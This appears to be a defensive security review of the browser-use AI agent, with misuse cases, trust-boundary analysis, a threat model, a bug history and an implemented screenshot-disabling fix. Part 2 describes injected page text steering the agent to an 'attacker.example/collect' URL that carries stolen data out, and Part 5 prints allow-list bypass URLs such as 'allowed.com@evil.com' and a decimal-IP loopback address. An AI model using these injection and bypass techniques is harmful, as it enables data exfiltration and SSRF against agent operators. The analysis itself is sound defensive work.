## Part 1: Misuse Case Diagram

Extends the use case diagram from the [Requirements and Use Cases](Requirements-and-Use-Cases)
page. Normal use is on the right of the boundary, attacker behaviour below it. Dashed arrows are
labelled `threatens` (a misuse case against a use case) and `mitigates` (a control against a misuse
case).

```mermaid
flowchart LR
    DEV([Developer])

    subgraph SYS["browser-use Agent (system boundary)"]
        direction TB
        UC1(["Look Up Information Online"])
        UC2(["Submit Web Form"])
        UC3(["Collect Data From Website"])
        C1(["Enforce Allowed Domains<br/>SecurityWatchdog"])
        C2(["Redact Secrets in Messages<br/>MessageManager"])
        C3(["Enforce Step Limit<br/>Agent"])
    end

    subgraph THREAT["Attacker goals"]
        direction TB
        M1(["Bypass the Allowed-Domain Check"])
        M2(["Exfiltrate Data in a Blocked URL"])
        M3(["Read a Secret From the Screenshot"])
        M4(["Steer the Agent With Injected Page Text"])
    end

    ATK([Malicious Web Page])
    LLM([AI Model Provider])
    REV([Reviewer, offstage])

    DEV --> UC1
    DEV --> UC2
    DEV --> UC3
    UC1 --> LLM
    UC3 --> REV

    ATK --> M1
    ATK --> M2
    ATK --> M3
    ATK --> M4

    M1 -. threatens .-> UC3
    M2 -. threatens .-> UC3
    M3 -. threatens .-> UC2
    M4 -. threatens .-> UC1

    C1 -. mitigates .-> M1
    C1 -. partly mitigates .-> M2
    C2 -. partly mitigates .-> M3
    C3 -. limits .-> M4

    classDef misuse fill:#f8d7da,stroke:#842029,color:#842029
    classDef control fill:#d1e7dd,stroke:#0f5132,color:#0f5132
    class M1,M2,M3,M4 misuse
    class C1,C2,C3 control
```

### Where each misuse case comes from

| Misuse case | Evidence |
|---|---|
| M1 Bypass the Allowed-Domain Check | CVE-2025-47241 (GHSA-x39x-9qw5-ghrf), CVSS 9.3, fixed in 0.1.45: a decoy domain in the HTTP auth username portion of a URL defeated `_is_url_allowed`. The same class recurred in PR #4866, where non-standard IPv4 forms defeated `block_ip_addresses`. |
| M2 Exfiltrate Data in a Blocked URL | Reproduced locally with `allowed_domains=['example.com']`: `BrowserSession.on_NavigateToUrlEvent` runs before `SecurityWatchdog.on_NavigateToUrlEvent`, so the request reaches the blocked host and the tab is only switched to `about:blank` afterwards. Anything in the URL has already been sent. |
| M3 Read a Secret From the Screenshot | Reproduced locally: with `sensitive_data` set, the page text sent to the model contained `<secret>customer_email</secret>`, but the screenshot showed the real address and the model repeated it in its own reasoning. With `use_vision=False` it never saw the value. |
| M4 Steer the Agent With Injected Page Text | The agent reads page content and chooses its next action from it, so text on a page is untrusted input to the decision loop. `Agent` warns about exactly this when `sensitive_data` is used without `allowed_domains` locked down (`agent/service.py:540`). |

### Partial mitigations, stated plainly

- **C1 does not fully stop M2.** The check runs, but after the request has left the machine.
- **C2 does not stop M3 at all when screenshots are on.** Redaction covers message text, not images.
- **C3 limits M4's blast radius** by capping how many steps an injected instruction can drive; it does not detect the injection.


## Part 2: Two Fully-Dressed Misuse Cases

Both are behaviours I reproduced on my own machine. The published CVE is covered separately under
the security bug history.

### Misuse Case 1: Exfiltrate Data in a Blocked URL

**Attacker.** The operator of a host that is *not* on the agent's allowed-domain list, who can get
text onto a page the agent reads. They want data out of the agent's session, and confirmation that
an automated client exists at that address.

**Preconditions.**

- The agent runs with `allowed_domains` configured, so its operator believes navigation is confined.
- The agent reads page content and chooses its next action from it, so page text is untrusted input.
- The attacker controls a host that records incoming requests.

**Attack scenario.**

1. The attacker places an instruction and a link on a page the agent will visit, with the data to steal in the query string: `https://attacker.example/collect?note=<value the agent holds>`.
2. The model reads that page text as part of its state and emits a `navigate` action for the URL.
3. `Tools.navigate` dispatches `NavigateToUrlEvent` with no check of its own (`browser_use/tools/service.py:510`).
4. `BrowserSession.on_NavigateToUrlEvent` (`browser_use/browser/session.py:907`) handles it first and tells Chrome to open the page. It is first because the session registers its own handlers at construction (`session.py:718`) while the watchdogs only attach later (`session.py:798`).
5. Chrome opens a connection to the attacker's host and sends the full URL. The attacker's log now holds the path, the query string, the client IP and the request headers.
6. `SecurityWatchdog.on_NavigateToUrlEvent` (`browser_use/browser/watchdogs/security_watchdog.py:35`) now runs, finds the host is not allowed, dispatches a `BrowserErrorEvent` and raises.
7. `SecurityWatchdog.on_NavigationCompleteEvent` (line 50) switches the tab to `about:blank`. The agent receives an error result and carries on with the task.

**Intervention points.**

- **Step 3.** `Tools.navigate` could consult the policy before dispatching. Cheap, but it copies security policy into the action layer, where it would have to be repeated for `search`, `go_back` and every other navigating action.
- **Step 4, the right place.** Either register `SecurityWatchdog`'s handler ahead of the session's, or have `BrowserSession.on_NavigateToUrlEvent` consult the policy before issuing the CDP command. The ordering is the defect; the check itself already exists and works.
- **Step 5, the strongest.** Enforce at the CDP layer with request interception, so no request leaves without a decision. This also covers redirects and subresource requests, which the URL-level check never sees.
- **Step 7 is cleanup, not prevention.** Switching to `about:blank` limits what the agent *sees*; it cannot recall a request that has already been sent.

**Consequence.** The attacker gains whatever was encoded in the URL, plus the agent's IP address and headers, and confirmation that an agent is running. The operator loses the guarantee they believed `allowed_domains` provided: the control stops the agent from *reading* the response, not from *sending* the request. Reproduced locally with `allowed_domains=['example.com']`, where the after-load handler logged the block, which it can only do if the page actually loaded.

### Misuse Case 2: Read a Secret From the Screenshot

**Attacker.** Anyone who receives the agent's screenshots or its stored run artifacts: the
third-party model provider, or a person with access to the saved conversation files on the machine.
They want the value that `sensitive_data` was supposed to keep out of the model's view.

**Preconditions.**

- The developer passes a secret through `sensitive_data` and refers to it in the task as `<secret>name</secret>`, believing the real value never reaches the model.
- `use_vision` is on, which is the default.
- The page displays the value once entered, which is normal for forms, confirmation pages and prefilled fields.

**Attack scenario.**

1. The developer supplies the secret via `sensitive_data` and writes the placeholder in the task.
2. `MessageManager._filter_sensitive_data` (`browser_use/agent/message_manager/service.py:577`) replaces the real value in message text, so the text channel is genuinely clean.
3. At execution time the registry substitutes the real value (`browser_use/tools/registry/service.py:442`) and the agent types it into the form.
4. The page now shows the value. The next step captures a screenshot, which nothing redacts.
5. The screenshot goes to the model provider with the next request.
6. The model reads the value off the image and repeats it in its own reasoning and in its final answer.
7. The value is written to disk in the saved conversation file and returned by `final_result()`.

**Intervention points.**

- **Step 4, the cheapest real fix.** Do not attach screenshots while `sensitive_data` is configured, unless the developer explicitly opts in. The Agent already owns this decision, since it is the component that decides `use_vision` at startup.
- **Step 4, the complete fix.** Redact the screenshot regions that contain secret values. `DOMWatchdog` knows each element's bounds, so the information needed exists, but this is considerably more work and fails open if the bounds are wrong.
- **Steps 6 and 7.** Apply the same redaction to model *output* and to stored artifacts, not only to input messages. Today the filter is one-directional, which is why the value reached the conversation file and the final answer.

**Consequence.** The secret reaches a third-party provider and is persisted on disk in the run artifacts, defeating the single promise the `sensitive_data` feature makes. Reproduced locally against `httpbin.org/forms/post`: with screenshots on, one of three saved conversation files contained the real address and the final answer repeated it; with `use_vision=False`, no file contained it.

## Part 3: Trust Boundary Diagram

Components grouped by trust zone. Every numbered arrow crosses a boundary where trust changes;
those ten crossings are the attack surface. Green is trusted, red is untrusted.

```mermaid
flowchart LR
    subgraph Z1["Zone 1: Developer"]
        SCRIPT["Script / CLI<br/>task text, settings"]
        ENV[".env<br/>API keys, secrets"]
    end

    subgraph Z7["Zone 7: MCP client"]
        MCPC["MCP client<br/>e.g. Claude Desktop"]
    end

    subgraph Z2["Zone 2: Agent process"]
        AGENT["Agent<br/>agent/service.py"]
        MM["MessageManager<br/>redaction"]
        TOOLS["Tools + registry"]
        SEC["SecurityWatchdog<br/>allow-list"]
        MCPS["MCP server<br/>mcp/server.py"]
    end

    subgraph Z3["Zone 3: Chrome"]
        CDP["CDP endpoint<br/>127.0.0.1, no auth"]
    end

    subgraph Z4["Zone 4: Websites"]
        WEB["Page content, forms,<br/>downloads"]
    end

    subgraph Z5["Zone 5: Third party"]
        LLM["Model provider API"]
        PH["PostHog telemetry"]
    end

    subgraph Z6["Zone 6: Local disk"]
        DISK["conversation files, history,<br/>downloads, config.json"]
    end

    SCRIPT -->|"1 task, sensitive_data"| AGENT
    ENV -->|"2 API keys"| AGENT
    MCPC -->|"10 tool calls"| MCPS
    MCPS --> AGENT
    AGENT --> TOOLS
    TOOLS -->|"3 CDP commands"| CDP
    CDP -->|"4 HTTP request"| WEB
    WEB -->|"5 page content"| CDP
    CDP --> AGENT
    AGENT -->|"6 messages + screenshots"| LLM
    LLM -->|"7 model output, actions"| AGENT
    AGENT -->|"8 files, logs, downloads"| DISK
    DISK -->|"9 config.json"| MCPS
    AGENT -->|"9b telemetry"| PH
    SEC -. checks 4, late .-> CDP
    MM -. redacts 6, text only .-> AGENT

    classDef untrusted fill:#f8d7da,stroke:#842029,color:#842029
    classDef trusted fill:#d1e7dd,stroke:#0f5132,color:#0f5132
    class WEB,MCPC untrusted
    class SCRIPT,ENV trusted
```

### What validates each crossing

| # | Crossing | What validates it | Who owns the check |
|---|---|---|---|
| 1 | Developer script to Agent | Pydantic models on every `Agent` parameter; secrets passed as `sensitive_data` and referenced by placeholder | `Agent`, pydantic |
| 2 | `.env` to provider client | Presence only. `ChatDeepSeek` raises if the key is missing (`deepseek/chat.py:56`). No scope, expiry or rotation | each `Chat*` class |
| 3 | Agent to Chrome over CDP | **Nothing.** The endpoint binds `127.0.0.1` on a random port (`local_browser_watchdog.py:115, 402`) and CDP has no authentication | nobody |
| 4 | Chrome to website | `SecurityWatchdog._is_url_allowed`, but **after** the request is issued (`security_watchdog.py:35`, see Misuse Case 1) | `SecurityWatchdog`, late |
| 5 | Website content into the agent's state | **Nothing semantic.** Content is truncated at 100,000 characters and serialized, never treated as untrusted instructions | nobody |
| 6 | Agent to model provider | `MessageManager._filter_sensitive_data` (`message_manager/service.py:577`) redacts message **text**; screenshots are not redacted | `MessageManager`, partial |
| 7 | Model output back into the agent | Structure is validated: `AgentOutput` is parsed by pydantic and action names must exist in the registry | `Agent`, `Tools` registry |
| 8 | Agent to local disk | Page-supplied download names pass `_sanitize_download_filename`; `upload_file` refuses paths outside `available_file_paths` (`tools/service.py:869`). Conversation files are written **unredacted** | `DownloadsWatchdog`, `Tools`; nobody for logs |
| 9 | `config.json` to MCP profile | **Nothing.** A malformed file is caught, replaced with a fresh default and written back, dropping `allowed_domains` (issue #6218, open, 2026-10-26) | nobody, fails open |
| 10 | External MCP client to MCP server | No authentication in `mcp/server.py`; `allowed_domains` applies only if the caller passes it or config supplies it | nobody |

### Findings, stated plainly

Crossings **3, 5, 9 and 10 validate nothing**. Crossings **4 and 6 validate partially**, and both
partial failures are the misuse cases in Part 2. Only crossings **1, 7 and 8** are meaningfully
checked, and 8 only for filenames and upload paths, not for the secrets written into logs.

### One place the project trusts something it should verify

**Crossing 5: page content entering the decision loop.** The agent reads whatever a website shows
and feeds it to the model as state. The structure of that content is handled carefully, with a DOM
tree, element indices and a character cap, but its *provenance* is never considered. Text written by
an attacker arrives in the same channel, and with the same authority, as the developer's own task.

If that trust is misplaced, the page is no longer data, it is instructions. A page can tell the model
to visit another address, type a value it was given into a different field, or download a file, and
the agent will do it, because deciding what to do next from page content is its entire purpose.
Crossing 4's late check limits where it can go, but as Misuse Case 1 shows, the request is sent
before the check runs. The project knows this: `Agent` warns when `sensitive_data` is configured
without `allowed_domains` locked down (`agent/service.py:540`), which is an acknowledgement that
page content can redirect the agent, handled with a warning rather than a control.

Runners-up worth naming: crossing 3, where any local process that can reach the CDP port can drive
the browser and read its session, and crossing 9, where a corrupt config file silently becomes an
allow-all profile.

## Part 4: Threat Model

The three most significant risks in browser-use's architecture. Two I reproduced locally; the third
is an open issue filed upstream. Supply chain risk is covered separately in Part 6.

### T1: Secrets reach the model provider and local disk through screenshots

| | |
|---|---|
| **Asset** | The values passed in `sensitive_data`: credentials, email addresses, personal data, plus the run artifacts that persist them |
| **STRIDE** | Information Disclosure |
| **OWASP** | A04:2021 Insecure Design. The redaction was designed for one channel, message text, while a second channel carrying the same data was left open. Secondarily A02:2021, sensitive data exposure |
| **Likelihood** | **High.** `use_vision` defaults to on, and any form that echoes what it was given, which is most of them, puts the value on screen |
| **Impact** | **High.** The secret leaves the machine to a third party and is written to disk in the conversation log and the final answer, where it stays after the run |
| **Mitigation** | In `browser_use/agent/service.py`, at the point where `use_vision` is resolved: refuse to attach screenshots while `sensitive_data` is configured, unless the developer opts in explicitly. The complete fix extends `MessageManager._filter_sensitive_data` (`message_manager/service.py:577`) to cover images and model output, not just input text |

**Why that component.** `Agent` is the only place that holds both facts at once: that secrets were
supplied, and whether screenshots are being sent. `BrowserSession` takes the screenshot but has
never heard of `sensitive_data`; `Tools` substitutes the secret but does not control vision. Putting
the check anywhere else means passing secret-awareness into a component that has no other reason to
know about it.

### T2: Requests leave before the allowed-domain check runs

| | |
|---|---|
| **Asset** | Data the agent holds, and reachability of hosts the operator intended to be off limits, including internal network addresses |
| **STRIDE** | Information Disclosure |
| **OWASP** | A10:2021 Server-Side Request Forgery. The agent issues requests to addresses chosen by content it read, which is what `allowed_domains` and `block_ip_addresses` exist to contain |
| **Likelihood** | **Medium to high.** It needs attacker-controlled text on a page the agent reads, which is the agent's normal working environment |
| **Impact** | **High.** Anything in the URL has already been sent when the check fires, and the operator believes the allow-list prevented it |
| **Mitigation** | In `browser_use/browser/session.py`: either register `SecurityWatchdog`'s handler ahead of the session's own (`_register_session_event_handlers`, line 718, runs at construction while `attach_all_watchdogs` runs at line 798), or consult the policy inside `BrowserSession.on_NavigateToUrlEvent` (line 907) before issuing the CDP command. The strongest version intercepts at the CDP layer so no request leaves undecided |

**Why that component.** `session.py` is the single point every navigation passes through. Putting
the check in `Tools.navigate` would work for one action and then have to be repeated in `search`,
`go_back` and `switch`, which is how a policy ends up enforced in four places and missing from the
fifth. The check itself is already correct and already owned by `SecurityWatchdog`; only its
position in the sequence is wrong.

### T3: A corrupt config file silently becomes an allow-all profile

| | |
|---|---|
| **Asset** | The browser security profile, specifically `allowed_domains`, and the user's saved configuration file |
| **STRIDE** | Elevation of Privilege, with Tampering as a side effect since the original file is overwritten |
| **OWASP** | A05:2021 Security Misconfiguration |
| **Likelihood** | **Medium.** It needs a malformed `config.json`, which a partial write, a disk error or a hand edit can produce |
| **Impact** | **High.** The agent silently gains unrestricted browsing, and the user's restrictions are destroyed rather than merely ignored, so the next run is unrestricted too |
| **Mitigation** | In `browser_use/config.py:349`: fail closed. On a parse failure, refuse to start, or fall back to a profile with `allowed_domains` empty, and never overwrite the original. Write the unreadable file aside as `config.json.corrupt` instead of replacing it |

**Why that component.** `config.py` owns reading the policy, so it is the only component that can
tell the difference between "the user asked for no restrictions" and "the restrictions could not be
read". By the time `mcp/server.py` receives a profile, both look identical, which is precisely how
the issue reporter found it (upstream issue #6218, open, filed 2026-10-26).

## Part 5: Security Bug History

### Bug 1: Allowed-domain bypass via HTTP auth credentials

**CVE-2025-47241 / GHSA-x39x-9qw5-ghrf**, critical, CVSS 9.3, affecting `browser-use <= 0.1.44`,
patched in 0.1.45. Advisory:
`https://github.com/browser-use/browser-use/security/advisories/GHSA-x39x-9qw5-ghrf`
Fix: PR #1561, merged 2025-05-03, `https://github.com/browser-use/browser-use/pull/1561`

Reported by researchers at ARIMLABS.AI. A URL such as `https://allowed.com@evil.com` passed the
allow-list, because `_is_url_allowed` in `browser_use/browser/context.py` read
`urlparse(url).netloc`, which is `allowed.com@evil.com`, and then stripped a port by splitting on
`:`. The decoy before the `@` is what the check saw; the browser connects to what comes after it.

**Architectural root cause.** The check compared a token the code *believed* was the host against
the policy, while the component that performs the request, the browser, resolves a different host.
The policy and its enforcer disagreed about what the destination was. Nothing about the layering
forced them to agree, because the check reads a string and the browser reads the URL.

**Structural or narrow?** Narrow in size, five lines added and six removed, plus a 21-line test, but
it did replace hand-rolled parsing with `urlparse(...).hostname`, which strips credentials and port
properly. A better primitive inside the same architecture, not a change to the architecture.

**OWASP:** A10:2021 Server-Side Request Forgery, since the control exists to stop the agent
requesting destinations the operator excluded. A01:2021 Broken Access Control also fits.

### Bug 2: `block_ip_addresses` bypass via non-standard IPv4 forms

Fixed by **PR #4866**, merged 2026-05-19,
`https://github.com/browser-use/browser-use/pull/4866`. The PR says it closes two high-severity
reports, GHSA-xrfv-gg9f-wwjp and GHSA-g27c-8gp4-28cv, described there as duplicates. **Both IDs
return 404 from the GitHub advisories API, so neither advisory is publicly readable**; I am citing
the merged PR, which I did read, not the advisories themselves.

`SecurityWatchdog._is_ip_address` recognised only what `ipaddress.ip_address()` accepts, the
canonical dotted quad and full IPv6. Chromium and the kernel resolver also accept decimal, hex,
octal and short forms, so `http://2130706433/` reached `127.0.0.1` while the check saw an ordinary
hostname and allowed it.

**Architectural root cause.** The same shape as Bug 1: the check canonicalises the host with one set
of rules, and the component that acts on it uses another. One is Python's `ipaddress` module, the
other is the browser's WHATWG host parser.

**Structural or narrow?** Wider than Bug 1, 28 lines added against 10 removed and 194 lines of new
tests, and the new code deliberately mirrors WHATWG canonicalisation, including NFKC normalisation,
percent-decoding, ideographic separators and `inet_aton`. Still a hand-written canonicaliser living
inside the watchdog, so it closed the known encodings rather than the class.

**OWASP:** A10:2021 Server-Side Request Forgery.

### The class reappeared, twice

These are two instances of one recurring defect: **trust decisions are made by matching text against
a policy, using rules that differ from the component that ultimately resolves and fetches the
address.** The evidence that the narrow fixes did not close the class is that it came back:

- 2025-05: credentials in the authority (CVE-2025-47241), fixed by reading `hostname`.
- 2026-05: alternative IPv4 encodings (PR #4866), fixed by mirroring WHATWG canonicalisation.
- 2026-10: **still open.** PR #6070, filed 2026-10-15, reports that the glob `*google.com` matches
  `evilgoogle.com`, because the pattern is treated as a suffix match rather than a domain boundary.
  Reported as high, CVSS 8.3, CWE-155. `https://github.com/browser-use/browser-use/pull/6070`

A structural fix would stop re-implementing the browser's host parsing and decide at the point the
request is made, using the host the browser itself resolved, which is the CDP-layer interception
described in my threat model entry T2. Each narrow fix so far has taught the checker one more
encoding; none has changed who gets to decide what the host is.

## Part 6: Supply Chain and Dependency Analysis

**SBOM:** `docs/sbom.json`, CycloneDX 1.6, generated with `cyclonedx-py environment` against the
project's own virtual environment. 237 components.

### Two numbers, and the gap

- **37** dependencies declared directly in `pyproject.toml` under `[project] dependencies`, plus 15
  more across nine optional extras.
- **237** packages in the SBOM. For comparison, `uv.lock` resolves **403** packages across every
  extra and platform.

Those 37 direct dependencies pull in dependencies of their own, several levels deep, and the
environment the SBOM was taken from also holds test and build tooling, so a project that names 37
packages actually ships and runs on hundreds.

### A dependency with a known vulnerability

**pypdf 6.15.0** — `GHSA-5jq2-8x83-x246`, also **CVE-2026-102994** and PYSEC-2026-4153, rated HIGH,
published 2026-10-01.

- Advisory: `https://github.com/py-pdf/pypdf/security/advisories/GHSA-5jq2-8x83-x246`
- NVD: `https://nvd.nist.gov/vuln/detail/CVE-2026-102994`
- **Affected range:** all versions before **6.18.0** (`introduced: 0`, `fixed: 6.18.0`). The
  installed version is 6.15.0, so it is in range.
- **What it breaks:** availability only. The CVSS v4 vector is
  `AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N` — `VA:H` is high availability impact,
  while `VC:N` and `VI:N` mean confidentiality and integrity are untouched. A crafted PDF with long
  indirect object headers that are not terminated by whitespace makes the parser run for a very long
  time.

I checked 237 installed packages against the OSV database; 22 carry at least one advisory. I am
reporting this one because it is the one my project's own code can actually reach.

### Is it reachable?

**Yes.** The call path is three steps and ends in attacker-controlled bytes:

1. `Tools.read_file` action — `browser_use/tools/service.py:1798`
2. `FileSystem.read_file` — `browser_use/filesystem/file_system.py`
3. `browser_use/filesystem/file_system.py:701-712`:
   ```python
   elif extension == 'pdf':
       import pypdf

       reader = pypdf.PdfReader(full_filename)
       num_pages = len(reader.pages)
       MAX_CHARS = 60000  # character-based limit
       for i, page in enumerate(reader.pages, 1):
           text = page.extract_text() or ''
   ```

Untrusted PDFs get there by the normal route: the agent downloads files from pages it visits, and
downloaded files become readable paths. So a page can serve a crafted PDF, the agent can be asked to
read it, and `pypdf.PdfReader` parses it inside the agent's own process. The `MAX_CHARS = 60000` cap
on line 706 does not help, because the cost is in parsing, which happens before any text is counted.

For contrast, several other flagged packages are **not** reachable this way: `PyJWT`, `urllib3`,
`cryptography` and `starlette` appear in the tree but are never imported by `browser_use`, so they
sit in the SBOM without a call path from this project's code.

### Provenance

**What is in place.** Releases publish to PyPI with `uv publish --trusted-publishing always`
(`.github/workflows/publish.yml:138`) using GitHub OIDC, with `id-token: write` and a protected
`release` environment, so PyPI can confirm the upload came from this repository's workflow. Workflow
actions are pinned to commit SHAs rather than tags, for example
`actions/checkout@11d5960a326750d5838078e36cf38b85af677262`, and the workflow has an explicit
"Verify release environment is protected (fail-closed)" gate. `uv.lock` pins every package with a
sha256 hash.

**What is missing.** There are no build attestations. The PyPI JSON API reports `provenance: null`
for both artifacts of 0.13.14, and the attestation endpoint
`https://pypi.org/integrity/browser-use/0.13.14/browser_use-0.13.14-py3-none-any.whl/provenance`
returns **HTTP 404**. The GitHub release for 0.13.14 carries no assets at all, so there is no `.sig`
or `.intoto.jsonl` either.

So a user downloading a release today can confirm *who published it* and that it was not altered in
transit, but **cannot prove it was built from the commit it claims**.

### OWASP mapping

- **A06:2021 Vulnerable and Outdated Components.** 22 of 237 installed packages carry advisories,
  and at least one, pypdf, is reachable from this project's own code on attacker-supplied input.
- **A08:2021 Software and Data Integrity Failures.** No build provenance is published, so consumers
  cannot verify the artifact-to-commit link. Trusted publishing, SHA-pinned actions and a
  hash-pinned lock file reduce but do not close this gap.

### One recommended change, and what it costs

**Publish PEP 740 build attestations with each release.** Trusted publishing is already configured,
which is the hard part; the missing piece is emitting the attestation. The smallest version is to
swap the publish step to `pypa/gh-action-pypi-publish`, which produces attestations by default under
the same OIDC identity, or to add `actions/attest-build-provenance` before the upload.

**Cost to maintainers:** one edit to `publish.yml` and one release cycle spent confirming the upload
still works, so perhaps an hour, with effectively no ongoing cost since it runs in CI. The real risk
is not effort but blast radius: it touches the release pipeline, so a mistake blocks publishing, and
it should be rehearsed against TestPyPI first. In return, every user can verify that the wheel on
PyPI was built from a specific commit in this repository, which is exactly the claim that cannot be
made today, and which the EU Cyber Resilience Act reporting obligations now expect.

## Part 7: Implement One Control

**Commit:** `162dd844` — `A5-Fix: Disable screenshots when sensitive_data is set in Agent`

### What it closes

- **Misuse Case 2**, "Read a Secret From the Screenshot"
- **Threat model entry T1**, secrets reaching the model provider and local disk through screenshots
- **Boundary crossing 6**, Agent to model provider, which previously redacted message text but sent
  unredacted images across the same boundary

### Before

`browser_use/agent/service.py` had no connection between secret handling and vision. With
`sensitive_data` set, `use_vision` stayed at its default of `True`, so every step attached a
screenshot. The only redaction was textual, in `MessageManager._filter_sensitive_data`
(`message_manager/service.py:577`). Tool setup at line 319 decided the screenshot *action*
separately:

```python
# browser_use/agent/service.py:319, before
exclude_actions = ['screenshot'] if use_vision != 'auto' else []
self.tools = Tools(exclude_actions=exclude_actions, ...)
```

### After

A new parameter at `browser_use/agent/service.py:170`:

```python
use_vision: bool | Literal['auto'] = True,
allow_vision_with_sensitive_data: bool = False,
```

and the control at `browser_use/agent/service.py:310-320`, placed deliberately **before** the tool
registry is built:

```python
# Screenshots are not redacted, so a secret typed into a page is readable in the image even
# though it is masked in the message text. Turn vision off while sensitive_data is in use
# unless the caller opts in. Done before the tools are built so the screenshot action is
# excluded too, not just the automatically attached screenshots.
if sensitive_data and use_vision is not False and not allow_vision_with_sensitive_data:
    logger.warning(
        'sensitive_data is set, so screenshots are disabled: secret values are masked in text but not in images. '
        'Pass allow_vision_with_sensitive_data=True to override.'
    )
    use_vision = False
```

Position matters. `use_vision='auto'` leaves a `screenshot` action in the registry that the model can
call on demand, so a control applied later would have closed the automatic channel and left the
on-demand one open. Setting `use_vision = False` before line 319 closes both.

### Verified behaviour

| Configuration | use_vision | `screenshot` action available |
|---|---|---|
| no secrets, default | `True` | no |
| **secrets, default** | **`False`** | no |
| **secrets, `use_vision='auto'`** | **`False`** | **no** |
| secrets, `allow_vision_with_sensitive_data=True` | `True` | no |
| no secrets, `use_vision='auto'` | `'auto'` | yes |

Only the two bold rows change; every other path behaves as before.

### Tests

```
python -m pytest tests/ci/security tests/ci/test_screenshot_exclusion.py --ignore=tests/ci/security/test_mcp_allowed_domains.py
→ 107 passed

python -m pytest tests/ci -k "vision"
→ 10 passed, 1242 deselected
```

`ruff check` and `ruff format` are clean. One test errors during setup,
`test_mcp_allowed_domains.py::test_dispatch_passes_none_when_allowed_domains_omitted`, with
`AttributeError: 'Server' object has no attribute 'add_request_handler'`. I confirmed it errors the
same way with my change stashed, so it is an `mcp` package version mismatch, not a regression.

### What it does not fix

- **It redacts nothing.** It removes a channel. If a developer opts in with
  `allow_vision_with_sensitive_data=True`, the leak returns in full.
- **It does not clean the other direction.** Once the model has produced text containing a secret,
  that text still flows into the history, the saved conversation file and `final_result()`. The
  filter remains one-directional.
- **It does nothing for secrets a page reveals on its own**, for instance a page that displays an
  account number the agent never typed. Only values passed through `sensitive_data` are considered.
- **It costs capability.** Agents handling secrets now run without vision, which makes some
  pages harder to work with. That is the trade I chose, and the opt-in flag exists for the
  developers who disagree.
